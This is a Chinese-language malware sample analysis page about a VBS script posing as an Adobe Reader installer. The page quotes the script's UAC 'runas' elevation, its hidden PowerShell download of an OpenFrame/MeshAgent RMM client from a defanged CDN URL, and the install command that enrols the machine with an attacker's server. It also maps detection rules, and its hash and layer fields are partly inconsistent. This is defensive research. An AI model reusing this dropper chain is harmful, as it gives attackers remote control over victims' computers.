---
type: sample-analysis
title: "Windows 2026-10 OpenFrame/MeshAgent（第 9 个武器化 RMM 生态）仿 Adobe Reader 安装脚本 .vbs（runas 提权 + BunnyCDN 伪 /huggingface/ 路径实样）"
track: 高危权限诱导
platform: Windows
family: "OpenFrame-MeshAgent-RMM-VBS"
sha256: 601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d
sample_date: "2026-10-19"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/601d15ced87e2adb/601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.vbs"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.zip"
parent_page: "wiki/[高危权限诱导] Permission Inducement/[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
attack_surface: ["Windows-VBS-Dropper", "Commercial-RMM-Abuse"]
coercion_mechanisms: ["fake-adobe-reader-installer-lure", "uac-runas-elevation"]
evasion_techniques: ["bunnycdn-fake-huggingface-path", "string-concatenated-rmm-server"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_event: "wiki/[高危权限诱导] Permission Inducement/[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
deception_subtype: commercial_rmm_abuse
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2026-10 OpenFrame/MeshAgent（第 9 个武器化 RMM 生态）仿 Adobe Reader 安装脚本 .vbs（runas 提权 + BunnyCDN 伪 /huggingface/ 路径实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`OpenFrame-MeshAgent-RMM-VBS` | 关联事件页：[[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d` |
| **归档 SHA-256（MalwareBazaar）** | `601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d` |
| **原始样本名 / 格式 / 体积** | `Adobe_Reader_en_install.vbs` / `vbs` / `771` bytes |
| **捕获时间 / 家族标签** | `2026-10-19` / `MeshAgent` |
| **本地解压样本路径（永久留存）** | [601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.vbs](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/601d15ced87e2adb/601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.vbs) |
| **本地原始加密归档（永久留存）** | [601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-10-19 实时捕获的 **全库第 9 个在野武器化商业/开源 RMM 远控生态——`OpenFrame`（基于 `MeshAgent` 演进的新兴云端远程管理代理）** 投递脚本 **`Adobe_Reader_en_install.vbs`**（仅 771 字节，极其精炼致命）。脚本冒充英文版 Adobe Reader 安装器，通过 `CreateObject("Shell.Application").ShellExecute "powershell.exe", "-ExecutionPolicy Bypass -WindowStyle Hidden -Command ...", "", "runas", 0` 借“安装 PDF 阅读器”合理心理预期诱导受害者直接点过系统 UAC 管理员提权弹窗；随后以最高权限从 BunnyCDN 伪造 AI 托管路径 **`hxxps://zulponame[.]b-cdn[.]net/huggingface/openframe-client_windows[.]zip`** 下载解压，执行 `openframe-client.exe install --serverUrl=stwilfrdbhamschuk[.]openframe[.]ai --initialKey=...` 将整台电脑永久纳管至攻击者云端 RMM 控制台！

### 实测字节级取证证据
- 完整 771 字节 UAC 提权 + 伪 HuggingFace CDN + OpenFrame RMM 纳管铁证：`sv = 'stwilfrdbhamschuk' & '.openframe' & '.ai'`、`Invoke-WebRequest -Uri 'hxxps://zulponame[.]b-cdn[.]net/huggingface/openframe-client_windows[.]zip'`、`openframe-client[.]exe install --serverUrl=...`、`ShellExecute(..., 'runas', 0)`。

## 3. 端到端诱骗与执行链条

借假 Adobe Reader 安装需求诱骗双击 `.vbs` 并顺理成章点过 UAC `runas` 弹窗 -> 隐藏 PowerShell 从 BunnyCDN 伪 `/huggingface/` 拉取 `openframe-client` -> 注册为系统级持久远控服务直连攻击者 `openframe[.]ai` 租户。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.vbs` 组合 `ShellExecute(..., 'runas')` + `b-cdn[.]net` 下载 + `install --serverUrl=` 直接 100% 静态判黑；`HSDR` 将非白名单 RMM 代理（涵盖全部 9 大在野 RMM 生态）的静默服务注册纳入最高级别阻断规则。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`commercial_rmm_abuse`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 771 字节纯明文 VBS，含完整下载 URL、runas 提权与 install 参数串，SG 静态门控可直接命中，含 SG。
- **落盘二进制精确校验**：`SHA-256 = 601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/601d15ced87e2adb/601d15ced87e2adb5602598f6156254edf67613cec451ba51de1b6c88627ab6d.vbs)

**实证复核摘要**：全明文 771 字节 VBS 可完整还原“runas 提权 → BunnyCDN 伪 /huggingface/ 路径下载 → OpenFrame RMM 注册”的完整链，静态证据充分。诱饵文本（仿 Adobe Reader）不在脚本字节内，需以投递链口径另行标注；本样本为商用 RMM 武器化滥用，无任何 UI 密码框语义。

**本地磁盘实测证据锚点**：
- VBScript 调用 `shell.ShellExecute "powershell.exe", "-ExecutionPolicy Bypass -WindowStyle Hidden ...", "", "runas", 0` 以隐藏窗口提权，PowerShell 经 `Invoke-WebRequest` 从 hxxps://zulponame[.]b-cdn[.]net/huggingface/openframe-client_windows[.]zip 下载并解压 openframe-client.exe。
- RMM 服务端域名由 `"stwilfrdbhamschuk" & ".openframe" & ".ai"` 拼接以规避静态匹配，install 命令行携带 --initialKey/--orgId/--userId 完成 OpenFrame 客户端接入。

**自查纠偏记录（较旧版报告修正项）**：
- MD 标题中的仿 Adobe Reader 安装诱饵未出现在 ground_truth 的 VBS 正文中，可能来自投递链外部语境而非脚本字节
- urls 字段末尾含单引号 '，系文本提取产物，非样本内容
<!-- CLAUDE_AUDIT_END -->
